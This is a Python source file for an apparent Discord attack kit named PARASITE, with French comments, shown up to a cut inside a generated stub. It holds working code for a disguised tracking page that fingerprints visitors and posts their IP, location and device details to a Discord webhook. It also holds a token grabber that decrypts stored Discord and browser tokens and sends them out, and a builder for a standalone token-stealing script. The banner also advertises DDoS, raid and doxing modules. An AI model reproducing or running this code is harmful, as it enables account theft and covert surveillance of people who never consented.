#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# ============================================================
#  PARASITE v3.1 - Discord Multi-Tool
#  core : ip grabber / token / cookie / builder / ddos / webhook
#  osint : dox / username / email / number / ip / sqli / scanner
#  discord : nuker / joiner / leaver / login / raid / spammer / report
# ============================================================

import os, sys, re, json, time, base64, random, string, socket
import threading, subprocess, ctypes, uuid, hashlib, glob, sqlite3, shutil
import tempfile, platform, getpass, webbrowser
import urllib.parse, urllib.request
from datetime import datetime
from concurrent import futures

if os.name == "nt":
    for _stream in (sys.stdout, sys.stderr):
        try:
            _stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
    os.system("")

try:
    import requests
except ImportError:
    requests = None

BASE = os.path.dirname(os.path.abspath(__file__))
CFG_PATH = os.path.join(BASE, "config.json")

TOOL_SITE = "https://github.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# ------------------------------------------------------------
#  UI
# ------------------------------------------------------------
NOCOLOR = "--no-color" in sys.argv

R="\033[0m"; B="\033[1m"; DIM="\033[2m"; RED="\033[91m"; GRN="\033[92m"
YEL="\033[93m"; BLU="\033[94m"; MAG="\033[95m"; CYA="\033[96m"; WHT="\033[97m"
DKRED="\033[38;5;88m"; PUR="\033[38;5;135m"; NVY="\033[38;5;99m"

if NOCOLOR:
    for _n in ("R","B","DIM","RED","GRN","YEL","BLU","MAG","CYA","WHT","DKRED","PUR","NVY"):
        globals()[_n] = ""

# ------------------------------------------------------------
#  ART (braille unicode, aucune dependance)
# ------------------------------------------------------------
LOGO = [
    "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢤⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀",
    "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⡾⠿⢿⡀⠀⠀⠀⠀⣠⣶⣿⣷⠀⠀⠀⠀",
    "⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣦⣴⣿⡋⠀⠀⠈⢳⡄⠀⢠⣾⣿⠁⠈⣿⡆⠀⠀⠀",
    "⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⠿⠛⠉⠉⠁⠀⠀⠀⠹⡄⣿⣿⣿⠀⠀⢹⡇⠀⠀⠀",
    "⠀⠀⠀⠀⠀⣠⣾⡿⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⣰⣏⢻⣿⣿⡆⠀⠸⣿⠀⠀⠀",
    "⠀⠀⠀⢀⣴⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣆⠹⣿⣷⠀⢘⣿⠀⠀⠀",
    "⠀⠀⢀⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠋⠉⠛⠂⠹⠿⣲⣿⣿⣧⠀⠀",
    "⠀⢠⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣿⣿⣿⣷⣾⣿⡇⢀⠀⣼⣿⣿⣿⣧⠀",
    "⠰⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⡘⢿⣿⣿⣿⠀",
    "⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⣷⡈⠿⢿⣿⡆",
    "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠁⢙⠛⣿⣿⣿⣿⡟⠀⡿⠀⠀⢀⣿⡇",
    "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣶⣤⣉⣛⠻⠇⢠⣿⣾⣿⡄⢻⡇",
    "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣦⣤⣾⣿⣿⣿⣿⣆⠁",
]

_LW = max(len(_l) for _l in LOGO)

# degrade vertical calcule sur la hauteur du logo (magenta -> violet -> bleu nuit)
_RAMP = [MAG, MAG, PUR, PUR, PUR, NVY, NVY]
LOGO_COLS = [_RAMP[i * len(_RAMP) // len(LOGO)] for i in range(len(LOGO))]

_L = {
 "P": ["██████╗ ", "██╔══██╗", "██████╔╝", "██╔═══╝ ", "██║     ", "╚═╝     "],
 "A": [" █████╗ ", "██╔══██╗", "███████║", "██╔══██║", "██║  ██║", "╚═╝  ╚═╝"],
 "R": ["██████╗ ", "██╔══██╗", "██████╔╝", "██╔══██╗", "██║  ██║", "╚═╝  ╚═╝"],
 "S": ["███████╗", "██╔════╝", "███████╗", "╚════██║", "███████║", "╚══════╝"],
 "I": ["██╗", "██║", "██║", "██║", "██║", "╚═╝"],
 "T": ["████████╗", "╚══██╔══╝", "   ██║   ", "   ██║   ", "   ██║   ", "   ╚═╝   "],
 "E": ["███████╗", "██╔════╝", "█████╗  ", "██╔══╝  ", "███████╗", "╚══════╝"],
}
TEXT_ROWS = ["".join(_L[c][i] for c in "PARASITE") for i in range(6)]
GRAD = [MAG, MAG, PUR, PUR, NVY, NVY]
ART_W = max(56, _LW, max(len(_l) for _l in TEXT_ROWS))

def banner(cfg=None):
    try:
        pad = lambda s: " " * max(0, (ART_W - len(s)) // 2) + s
        for i, l in enumerate(LOGO):
            print(f"{LOGO_COLS[i % len(LOGO_COLS)]}{pad(l.ljust(_LW))}{R}")
        for i, l in enumerate(TEXT_ROWS):
            print(f"{GRAD[i]}{B}{pad(l.rstrip())}{R}")
    except Exception:
        print("PARASITE")
    try:
        print(f"{DIM}{'discord multi-tool  ::  v3.1  ::  41 modules':^{ART_W}}{R}")
        if cfg:
            hook = "webhook: defini" if cfg.get("webhook") else "webhook: non defini"
            print(f"{DIM}{hook:^{ART_W}}{R}")
        print()
    except Exception:
        print()

def clear():
    os.system("cls" if os.name == "nt" else "clear")

def ok(m):   print(f"{GRN}[+]{R} {m}")
def err(m):  print(f"{RED}[-]{R} {m}")
def warn(m): print(f"{YEL}[!]{R} {m}")
def info(m): print(f"{CYA}[*]{R} {m}")
def out(m):  print(f"{DIM}    {m}{R}")

def ask(p, default=""):
    v = input(f"{WHT}[?]{R} {p}" + (f" {DIM}({default}){R}" if default else "") + " : ").strip()
    return v or default

def ask_int(p, default, lo=None, hi=None):
    while True:
        raw = ask(p, str(default))
        try:
            v = int(raw)
        except ValueError:
            err("valeur numerique attendue")
            continue
        if lo is not None and v < lo:
            err(f"minimum {lo}")
            continue
        if hi is not None and v > hi:
            err(f"maximum {hi}")
            continue
        return v

def confirm(p, default="n"):
    return ask(p + " (o/n)", default).lower().startswith("o")

def pause():
    input(f"\n{DIM}entree pour continuer...{R}")

def box(title, lines):
    print(f"{DKRED}╭─{R} {WHT}{title}{R} {DKRED}{'─' * max(0, 52 - len(title))}╮{R}")
    for l in lines:
        print(f"{DKRED}│{R} {l}")
    print(f"{DKRED}╰{'─' * 56}╯{R}")

def open_url(url):
    try:
        webbrowser.open(url, new=2)
        return True
    except Exception:
        return False

def clip(text):
    return clipboard(text)

# ------------------------------------------------------------
#  DEPENDANCES
# ------------------------------------------------------------
_FAILED_DEPS = set()

def _have(mod, attr=None):
    try:
        m = __import__(mod, fromlist=["_"])
        if attr:
            for part in attr.split("."):
                m = getattr(m, part)
        return True
    except Exception:
        return False

def ensure(mod, pipname=None, attr=None):
    if _have(mod, attr):
        return True
    pipname = pipname or mod.split(".")[0]
    if pipname in _FAILED_DEPS:
        return False
    info(f"dependance manquante : {pipname} -> installation...")
    for cmd in ([sys.executable, "-m", "pip", "install", "--upgrade", pipname],
                [sys.executable, "-m", "pip", "install", "--user", "--upgrade", pipname]):
        try:
            subprocess.run(cmd, capture_output=True, check=False)
        except Exception:
            pass
        if _have(mod, attr):
            ok(f"{pipname} installe")
            return True
    _FAILED_DEPS.add(pipname)
    err(f"{pipname} indisponible pour cet interpreteur :")
    out(sys.executable)
    out(f'installe-le avec : "{sys.executable}" -m pip install {pipname}')
    return False

_CRYPTO = None
def need_crypto(verbose=True):
    global _CRYPTO
    if _CRYPTO is not None:
        return _CRYPTO
    _CRYPTO = ensure("cryptography.hazmat.primitives.ciphers.aead", "cryptography", "AESGCM")
    if not _CRYPTO and verbose:
        warn("dechiffrement indisponible : seuls les tokens en clair seront lus")
    return _CRYPTO

def need_requests():
    global requests
    if requests is not None:
        return True
    if ensure("requests"):
        import requests as _r
        requests = _r
        return True
    return False

def deps_line():
    d = lambda m, a=None: f"{GRN}ok{R}" if _have(m, a) else f"{RED}manquant{R}"
    print(f"{DIM}deps : requests {d('requests')} | flask {d('flask','Flask')} | "
          f"crypto {d('cryptography.hazmat.primitives.ciphers.aead','AESGCM')} | "
          f"phone {d('phonenumbers')}{R}")
    print(f"{DIM}python : {sys.executable}{R}")
    print()

# ------------------------------------------------------------
#  CONFIG
# ------------------------------------------------------------
DEFAULTS = {
    "webhook": "", "default_port": 8080, "redirect": "",
    "threads": 200, "duration": 1000, "color": 0x7C5CFF, "auto_open": True,
}

class Config:
    def __init__(self):
        self.data = dict(DEFAULTS)
        try:
            self.data.update(json.load(open(CFG_PATH, encoding="utf-8")))
        except Exception:
            pass
    def get(self, k):     return self.data.get(k, DEFAULTS.get(k))
    def set(self, k, v):
        self.data[k] = v
        try:
            json.dump(self.data, open(CFG_PATH, "w", encoding="utf-8"), indent=2)
        except Exception:
            pass

CFG = Config()

# ------------------------------------------------------------
#  LOGS
# ------------------------------------------------------------
LOG_DIR = os.path.join(BASE, "logs")

def log(kind, payload):
    try:
        os.makedirs(LOG_DIR, exist_ok=True)
        p = os.path.join(LOG_DIR, f"{kind}_{datetime.now():%Y%m%d}.jsonl")
        payload = dict(payload)
        payload["_ts"] = datetime.now().isoformat(timespec="seconds")
        with open(p, "a", encoding="utf-8") as f:
            f.write(json.dumps(payload, ensure_ascii=False) + "\n")
    except Exception:
        pass

def clipboard(text):
    try:
        if os.name == "nt":
            subprocess.run("clip", input=text.encode(), shell=True, check=False)
            return True
        subprocess.run(["xclip", "-selection", "clipboard"], input=text.encode(), check=False)
        return True
    except Exception:
        return False

# ------------------------------------------------------------
#  WEBHOOK
# ------------------------------------------------------------
def send_webhook(url, content=None, embeds=None, username=None, avatar=None):
    if not url or not need_requests():
        return False
    payload = {}
    if content:  payload["content"] = content[:1900]
    if embeds:   payload["embeds"] = embeds[:10]
    if username: payload["username"] = username[:80]
    if avatar:   payload["avatar_url"] = avatar
    for attempt in range(3):
        try:
            r = requests.post(url, json=payload, timeout=15)
            if r.status_code in (200, 204):
                return True
            if r.status_code == 429:
                time.sleep(float(r.json().get("retry_after", 2)))
                continue
            return False
        except Exception:
            time.sleep(1.5)
    return False

def valid_webhook(url):
    if not url or not need_requests():
        return False
    try:
        return requests.get(url, timeout=10).status_code == 200
    except Exception:
        return False

def pick_hook():
    h = ask("webhook discord (entree = celui de la config)", CFG.get("webhook"))
    if h and valid_webhook(h):
        CFG.set("webhook", h)
    elif h:
        warn("webhook non valide, envoi tente quand meme")
    return h

# ------------------------------------------------------------
#  IP GRABBER
# ------------------------------------------------------------
PNG_1X1 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg=="
)

TPL_HEAD = """<!doctype html><html><head><meta charset="utf-8">
<title>__TITLE__</title><meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#0b0d11;color:#e7e9ee;font-family:system-ui,sans-serif}
.card{background:#141821;border:1px solid #212836;border-radius:14px;padding:34px 30px;max-width:400px;text-align:center}
h1{margin:0 0 10px;font-size:19px}p{color:#8b95a6;font-size:14px;line-height:1.55;margin:0}
.spin{width:36px;height:36px;border-radius:50%;border:3px solid #262d3c;border-top-color:#8b5cf6;
margin:0 auto 18px;animation:s .8s linear infinite}@keyframes s{to{transform:rotate(360deg)}}
.bar{height:4px;background:#212836;border-radius:2px;overflow:hidden;margin-top:18px}
.bar i{display:block;height:100%;width:40%;background:#8b5cf6;animation:m 1.4s ease-in-out infinite}
@keyframes m{0%{margin-left:-40%}100%{margin-left:100%}}
</style></head><body><div class="card"><div class="spin"></div>
<h1>__TITLE__</h1><p>__TEXT__</p><div class="bar"><i></i></div></div>
"""

TPL_JS = """<script>
(async()=>{
 const d={};
 try{ const j=await (await fetch("https://api.ipify.org?format=json")).json(); d.public_ip=j.ip; }catch(e){}
 d.ua=navigator.userAgent; d.platform=navigator.platform; d.lang=navigator.language;
 d.langs=(navigator.languages||[]).join(","); d.cores=navigator.hardwareConcurrency||0;
 d.mem=navigator.deviceMemory||0; d.touch=navigator.maxTouchPoints||0;
 d.screen=screen.width+"x"+screen.height; d.dpr=devicePixelRatio;
 d.tz=Intl.DateTimeFormat().resolvedOptions().timeZone;
 d.tzoff=new Date().getTimezoneOffset(); d.ref=document.referrer; d.href=location.href;
 try{ const gl=document.createElement("canvas").getContext("webgl");
      const dbg=gl.getExtension("WEBGL_debug_renderer_info");
      d.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL); }catch(e){}
 try{ const c=document.createElement("canvas"); const x=c.getContext("2d");
      x.textBaseline="top"; x.font="14px Arial"; x.fillText("parasite",2,2);
      d.canvas=c.toDataURL().slice(-64); }catch(e){}
 try{
   const r=await fetch("/log",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(d)});
   const j=await r.json();
   if(j.redirect){ setTimeout(()=>location.href=j.redirect, 1200); }
 }catch(e){}
})();
</script></body></html>"""

TEMPLATES = {
    "1": ("Verification de securite", "Analyse de votre session en cours, un instant."),
    "2": ("Chargement du contenu", "Le contenu va s'afficher, merci de patienter."),
    "3": ("Redirection", "Redirection en cours vers la destination."),
}

def page_html(title, text, redirect):
    js = TPL_JS if redirect else TPL_JS.replace("if(j.redirect)", "if(0)")
    return TPL_HEAD.replace("__TITLE__", title).replace("__TEXT__", text) + js

def ip_grabber():
    clear(); banner(CFG)
    if not ensure("flask", attr="Flask"):
        return pause()
    from flask import Flask, request, Response

    box("Configuration", [f"{WHT}1{R} verification   {WHT}2{R} chargement   {WHT}3{R} redirection"])
    tpl = ask("template", "1")
    title, text = TEMPLATES.get(tpl, TEMPLATES["1"])
    port = ask_int("port d'ecoute", CFG.get("default_port"), 1, 65535)
    CFG.set("default_port", port)
    hook = pick_hook()
    label = ask("nom de campagne", "parasite")
    redirect = ask("url de redirection apres capture (vide = aucune)", CFG.get("redirect"))
    if redirect:
        CFG.set("redirect", redirect)
    geo = confirm("geolocaliser les IP capturees", "o")
    if hook and not need_requests():
        return pause()

    app = Flask("parasite")
    state = {"n": 0}

    def real_ip():
        xff = request.headers.get("X-Forwarded-For")
        return xff.split(",")[0].strip() if xff else request.remote_addr

    def geo_of(ip):
        if not geo or not need_requests():
            return "?"
        try:
            d = requests.get(f"http://ip-api.com/json/{ip}?fields=status,country,city,isp,as",
                             timeout=6).json()
            if d.get("status") == "success":
                return f"{d.get('city')}, {d.get('country')} / {d.get('isp')}"
        except Exception:
            pass
        return "?"

    def push(title_, fields):
        state["n"] += 1
        print(f"\n{MAG}--- capture #{state['n']} ---{R}")
        for f in fields:
            print(f"  {CYA}{f['name']:<13}{R} {f['value']}")
        log("ip", {"ip": real_ip(), "fields": fields})
        if hook:
            send_webhook(hook, username=f"Parasite | {label}", embeds=[{
                "title": title_, "color": CFG.get("color"), "fields": fields,
                "footer": {"text": f"capture #{state['n']} - {datetime.now():%d/%m/%Y %H:%M:%S}"}
            }])

    @app.route("/")
    def index():
        return Response(page_html(title, text, redirect), mimetype="text/html")

    @app.route("/img.png")
    def pixel():
        ip = real_ip()
        push("Pixel ouvert", [
            {"name": "IP", "value": f"`{ip}`", "inline": True},
            {"name": "Geo", "value": f"`{geo_of(ip)}`", "inline": True},
            {"name": "UA", "value": f"`{request.headers.get('User-Agent','?')[:120]}`"},
            {"name": "Referer", "value": f"`{request.headers.get('Referer','-')}`", "inline": True},
        ])
        return Response(PNG_1X1, mimetype="image/png")

    @app.route("/log", methods=["POST"])
    def log_route():
        d = request.get_json(silent=True) or {}
        ip = real_ip()
        push("Session capturee", [
            {"name": "IP", "value": f"`{ip}`", "inline": True},
            {"name": "IP annoncee", "value": f"`{d.get('public_ip','-')}`", "inline": True},
            {"name": "Geo", "value": f"`{geo_of(ip)}`", "inline": True},
            {"name": "User-Agent", "value": f"`{d.get('ua','?')[:200]}`"},
            {"name": "Plateforme", "value": f"`{d.get('platform','?')}`", "inline": True},
            {"name": "GPU", "value": f"`{d.get('gpu','?')[:120]}`", "inline": True},
            {"name": "Ecran", "value": f"`{d.get('screen','?')} @{d.get('dpr','?')}x`", "inline": True},
            {"name": "CPU/RAM", "value": f"`{d.get('cores','?')} cores / {d.get('mem','?')} Go`", "inline": True},
            {"name": "Fuseau", "value": f"`{d.get('tz','?')}` (UTC{d.get('tzoff','?')})", "inline": True},
            {"name": "Langues", "value": f"`{d.get('langs') or d.get('lang','?')}`", "inline": True},
            {"name": "Canvas", "value": f"`{d.get('canvas','?')[:60]}`", "inline": True},
            {"name": "Referer", "value": f"`{d.get('ref','-')[:150]}`"},
            {"name": "Cible", "value": f"`{d.get('href','?')[:150]}`"},
        ])
        return {"ok": True, "redirect": redirect}

    print(f"\n{GRN}serveur actif{R} -> http://0.0.0.0:{port}")
    info(f"expose avec : ngrok http {port}")
    info("page : /   |   pixel : /img.png")
    try:
        app.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)
    except KeyboardInterrupt:
        pass
    ok(f"{state['n']} capture(s) enregistree(s) dans logs/")
    pause()

# ------------------------------------------------------------
#  CRYPTO / NAVIGATEURS
# ------------------------------------------------------------
TOKEN_RE = re.compile(r"(mfa\.[\w-]{84}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{38,110})")
ENC_RE   = re.compile(r"dQw4w9WgXcQ:[A-Za-z0-9+/=:_-]{20,}")

# Les clients Discord stockent leurs donnees dans %APPDATA% (userData Electron),
# pas dans %LOCALAPPDATA% qui n'est que le dossier d'installation.
TARGETS = {
    "Discord":             r"%APPDATA%\discord",
    "Discord local":       r"%LOCALAPPDATA%\Discord",
    "Discord PTB":         r"%APPDATA%\discordptb",
    "Discord PTB local":   r"%LOCALAPPDATA%\DiscordPTB",
    "Discord Canary":      r"%APPDATA%\discordcanary",
    "Discord Canary local": r"%LOCALAPPDATA%\discordcanary",
    "Discord Dev":         r"%APPDATA%\discorddevelopment",
    "Discord Dev local":   r"%LOCALAPPDATA%\discorddevelopment",
    "Chrome":              r"%LOCALAPPDATA%\Google\Chrome\User Data",
    "Chrome Beta":         r"%LOCALAPPDATA%\Google\Chrome Beta\User Data",
    "Chrome SxS":          r"%LOCALAPPDATA%\Google\Chrome SxS\User Data",
    "Edge":                r"%LOCALAPPDATA%\Microsoft\Edge\User Data",
    "Brave":               r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data",
    "Vivaldi":             r"%LOCALAPPDATA%\Vivaldi\User Data",
    "Yandex":              r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data",
    "Opera":               r"%APPDATA%\Opera Software\Opera Stable",
    "Opera GX":            r"%APPDATA%\Opera Software\Opera GX Stable",
    "Slack":               r"%APPDATA%\Slack",
    "VS Code":             r"%APPDATA%\Code",
    "Notion":              r"%APPDATA%\Notion",
}

def _dpapi(data):
    class BLOB(ctypes.Structure):
        _fields_ = [("cbData", ctypes.c_ulong), ("pbData", ctypes.POINTER(ctypes.c_char))]
    buf = ctypes.create_string_buffer(data, len(data))
    bi = BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    bo = BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(bi), None, None, None, None, 0, ctypes.byref(bo)):
        raise OSError("DPAPI fail")
    try:
        return ctypes.string_at(bo.pbData, bo.cbData)
    finally:
        ctypes.windll.kernel32.LocalFree(bo.pbData)

def _master_key(base):
    ls = os.path.join(base, "Local State")
    if not os.path.isfile(ls):
        return None
    try:
        raw = base64.b64decode(json.load(open(ls, encoding="utf-8"))["os_crypt"]["encrypted_key"])
        return _dpapi(raw[5:] if raw[:5] == b"DPAPI" else raw)
    except Exception:
        return None

def _aes_gcm(key, blob):
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    parts = blob.split(":")
    if len(parts) == 3:
        iv, ct, tag = (base64.b64decode(p) for p in parts)
    else:
        iv = base64.b64decode(parts[0])
        rest = base64.b64decode(parts[1])
        ct, tag = rest[:-16], rest[-16:]
    return AESGCM(key).decrypt(iv, ct + tag, None).decode("utf-8", "replace")

def _safe_listdir(path):
    try:
        return os.listdir(path)
    except Exception:
        return []

def profile_dirs(base):
    cands = [base] + [os.path.join(base, p) for p in _safe_listdir(base)]
    keep = []
    for c in cands:
        if not os.path.isdir(c):
            continue
        if os.path.isdir(os.path.join(c, "Network")) or \
           os.path.isdir(os.path.join(c, "Local Storage")):
            keep.append(c)
    return keep

def profiles(base):
    return [os.path.join(p, "Local Storage", "leveldb")
            for p in profile_dirs(base)
            if os.path.isdir(os.path.join(p, "Local Storage", "leveldb"))]

# ------------------------------------------------------------
#  TOKEN GRABBER (local)
# ------------------------------------------------------------
def harvest_tokens():
    found = {}
    crypto = need_crypto(verbose=False)
    for name, raw in TARGETS.items():
        base = os.path.expandvars(raw)
        if not os.path.isdir(base):
            continue
        key = _master_key(base) if crypto else None
        for p in profiles(base):
            files = [os.path.join(p, f) for f in _safe_listdir(p)
                     if f.endswith((".ldb", ".log"))]
            for f in files:
                try:
                    data = open(f, "rb").read().decode("latin-1")
                except Exception:
                    continue
                if key:
                    for enc in ENC_RE.findall(data):
                        try:
                            found[_aes_gcm(key, enc[12:])] = name
                        except Exception:
                            pass
                for plain in TOKEN_RE.findall(data):
                    found.setdefault(plain, name)
    for ff in glob.glob(os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles\*\webappsstore.sqlite")):
        try:
            data = open(ff, "rb").read().decode("latin-1")
        except Exception:
            continue
        for plain in TOKEN_RE.findall(data):
            found.setdefault(plain, "Firefox")
    return found

def token_info(tok):
    if not need_requests():
        return None, "no-requests"
    try:
        r = requests.get("https://discord.com/api/v9/users/@me", timeout=10,
                         headers={"Authorization": tok, "User-Agent": "Mozilla/5.0"})
        if r.status_code == 401:
            return None, "invalide"
        if r.status_code == 429:
            return None, "rate-limit"
        if r.status_code != 200:
            return None, f"http {r.status_code}"
        return r.json(), "ok"
    except Exception as e:
        return None, type(e).__name__

def grab_local():
    clear(); banner(CFG)
    if os.name != "nt":
        warn("optimise Windows, resultats partiels ailleurs")
    need_crypto()
    if not need_requests():
        return pause()
    hook = pick_hook()
    check = confirm("valider chaque token aupres de l'API", "o")
    info("scan en cours...\n")

    found = harvest_tokens()
    if not found:
        warn("aucun token (ferme les navigateurs puis relance)")
        return pause()

    lines, valid = [], 0
    for tok, src in found.items():
        tag = ""
        if check and requests:
            d, st = token_info(tok)
            if d:
                valid += 1
                tag = f" {GRN}-> {d['username']} ({d.get('id')}){R}"
            else:
                tag = f" {DIM}({st}){R}"
            time.sleep(0.6)
        lines.append(f"{CYA}{src:<20}{R} {tok[:36]}...{tok[-6:]}{tag}")
        print(f"  {lines[-1]}")

    print()
    ok(f"{len(found)} token(s) - {valid} valide(s)")
    log("tokens", {"tokens": [{"src": s, "token": t} for t, s in found.items()]})

    if hook:
        chunks, cur = [], []
        for l in lines:
            cur.append(re.sub(r"\x1b\[[0-9;]*m", "", l))
            if len(cur) == 6:
                chunks.append(cur); cur = []
        if cur:
            chunks.append(cur)
        for c in chunks:
            send_webhook(hook, username="Parasite | Tokens",
                         content=f"**{len(found)} token(s)**\n```" + "\n".join(c) + "```")
        ok("envoye au webhook")

    if confirm("sauvegarder dans tokens.txt", "o"):
        with open(os.path.join(BASE, "tokens.txt"), "w", encoding="utf-8") as f:
            for tok, src in found.items():
                f.write(f"{src}|{tok}\n")
        ok("tokens.txt ecrit")
    if confirm("copier le premier token dans le presse-papiers", "o"):
        ok("copie") if clip(next(iter(found))) else warn("presse-papiers indisponible")
    pause()

# ------------------------------------------------------------
#  TOKEN GRABBER (stub .py autonome, zero dependance)
# ------------------------------------------------------------
STUB_TOK = r'''# -*- coding: utf-8 -*-
# genere par Parasite - aucune dependance requise
import os, re, sys, json, time, base64, ctypes, glob, platform, socket, getpass
import urllib.request, urllib.error

HOOK  = "__HOOK__"
LABEL = "__LABEL__"
UA    = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

try:
    HERE = os.path.dirname(os.path.abspath(sys.argv[0]))
except Exception:
    HERE = os.getcwd()
LOG  = os.path.join(HERE, "parasite_debug.log")
DUMP = os.path.join(HERE, "parasite_tokens.txt")

def dbg(m):
    line = "[%s] %s" % (time.strftime("%H:%M:%S"), m)
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass
    try:
        print(line)
    except Exception:
        pass

TOKRE = re.compile(r"(mfa\.[\w-]{84}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{38,110})")
ENCRE = re.compile(r"dQw4w9WgXcQ:[A-Za-z0-9+/=]{20,}")

# les clients Discord vivent dans %APPDATA% (userData), les deux bases sont testees
TARGETS = [
    ("Discord",        r"%APPDATA%\discord"),
    ("Discord",        r"%LOCALAPPDATA%\Discord"),
    ("Discord PTB",    r"%APPDATA%\discordptb"),
    ("Discord PTB",    r"%LOCALAPPDATA%\DiscordPTB"),
    ("Discord Canary", r"%APPDATA%\discordcanary"),
    ("Discord Canary", r"%LOCALAPPDATA%\discordcanary"),
    ("Discord Dev",    r"%APPDATA%\discorddevelopment"),
    ("Discord Dev",    r"%LOCALAPPDATA%\discorddevelopment"),
    ("Chrome",         r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    ("Chrome Beta",    r"%LOCALAPPDATA%\Google\Chrome Beta\User Data"),
    ("Edge",           r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    ("Brave",          r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
    ("Vivaldi",        r"%LOCALAPPDATA%\Vivaldi\User Data"),
    ("Opera",          r"%APPDATA%\Opera Software\Opera Stable"),
    ("Opera GX",       r"%APPDATA%\Opera Software\Opera GX Stable"),
]

_S = bytes([
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16])

def _xt(a):
    return ((a << 1) ^ 0x1b) & 0xff if a & 0x80 else (a << 1) & 0xff

def _mul(a, b):
    p = 0
    for _ in range(8):
        if b & 1: p ^= a
        a = _xt(a); b >>= 1
    return p

def _expand(key):
    nk, nr = 8, 14
    w = [list(key[4*i:4*i+4]) for i in range(nk)]
    rc = 1
    for i in range(nk, 4*(nr+1)):
        t = list(w[i-1])
        if i % nk == 0:
            t = [_S[b] for b in t[1:] + t[:1]]
            t[0] ^= rc
            rc = _xt(rc)
        elif i % nk == 4:
            t = [_S[b] for b in t]
        w.append([w[i-nk][j] ^ t[j] for j in range(4)])
    flat = []
    for word in w: flat.extend(word)
    return flat

def _shift(s):
    o = [0]*16
    for c in range(4):
        for r in range(4):
